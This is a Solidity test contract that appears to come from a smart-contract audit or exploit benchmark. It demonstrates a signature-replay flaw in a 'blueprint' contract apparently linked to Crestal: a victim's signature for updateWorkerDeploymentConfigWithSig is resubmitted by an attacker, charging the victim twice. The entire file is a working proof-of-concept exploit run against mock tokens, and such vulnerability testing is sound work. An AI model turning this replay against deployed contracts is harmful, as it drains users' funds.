// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_420_L03_r1 is ExhibitHarness {
    address constant WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    uint256 constant PK = 0xA11CE;

    function exploit() internal override {
        address victim = vm.addr(PK);
        address attacker = address(0xBEEF);
        bytes32 pid = bytes32(uint256(0x1234));
        string memory cfg = "config-v1";
        string memory url = "app.crestal.network";

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 0);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(pid, "proposal", WORKER, "url", address(mockToken));

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, cfg, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // victim executes once (pays 100e18)
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        // attacker replays the exact same signature (victim pays again)
        vm.prank(attacker);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), pid, requestID, cfg, sig);

        assertEq(mockToken.balanceOf(victim), 800e18, "victim should have paid twice");
    }
}
